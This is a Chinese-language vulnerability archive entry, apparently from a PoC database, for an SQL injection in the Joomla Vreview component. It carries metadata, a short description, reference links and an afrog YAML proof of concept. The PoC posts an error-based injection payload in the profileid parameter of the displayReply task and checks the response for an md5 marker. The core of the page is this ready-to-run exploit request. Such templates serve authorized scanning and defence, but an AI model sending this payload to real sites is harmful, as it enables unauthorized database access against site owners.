---
title: 'joomla-component-vreview-sql: Joomla Component Vreview sql'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla Component Vreview
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/joomla-component-vreview-sql.yaml
biupoc_url: https://poc.biu.life/ti/aCb_2SEsbQ2ZXn_X1Br1a9r3wknovdB2YxCerwizNSS1qrL0KWMhJ2VtKePb6Dc9rvI-lfzH_wyhImAndESp56EpgA
references:
- https://privdayz.com/exploits/joomla-component-vreview-1-9-11-sql-injection/
- https://blog.csdn.net/xiru9972/article/details/115216099
- https://github.com/0ps/pocassistdb
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://www.unisyue.com/Service_Support/31/tzk/xy/2388.html
---

# joomla-component-vreview-sql: Joomla Component Vreview sql

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aCb_2SEsbQ2ZXn_X1Br1a9r3wknovdB2YxCerwizNSS1qrL0KWMhJ2VtKePb6Dc9rvI-lfzH_wyhImAndESp56EpgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla Component Vreview
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla Component Vreview 存在SQL注入漏洞

## PoC

```yaml
id: joomla-component-vreview-sql

info:
  name: Joomla Component Vreview sql
  author: 南方有梦
  severity: high
  verified: true
  description: |-
    Joomla Component Vreview 存在SQL注入漏洞
  tags: joomla,component,vrreview,sql
  created: 2024/02/29

set:
  r1: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: POST
      path: /index.php?option=com_vreview&task=displayReply
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: profileid=-8511 OR 1 GROUP BY CONCAT(0x7e,md5({{r1}}),0x7e,FLOOR(RAND(0)*2)) HAVING MIN(0)#
      follow_redirects: true
    expression: response.body.bcontains(bytes(substr(md5(string(r1)), 0, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_joomla-component-vreview-sql-joomla-component-vreview-sql.yaml`](../../pocs/2025/2025_joomla-component-vreview-sql-joomla-component-vreview-sql.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/joomla-component-vreview-sql.yaml
- https://privdayz.com/exploits/joomla-component-vreview-1-9-11-sql-injection/
- https://blog.csdn.net/xiru9972/article/details/115216099
- https://github.com/0ps/pocassistdb
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://www.unisyue.com/Service_Support/31/tzk/xy/2388.html
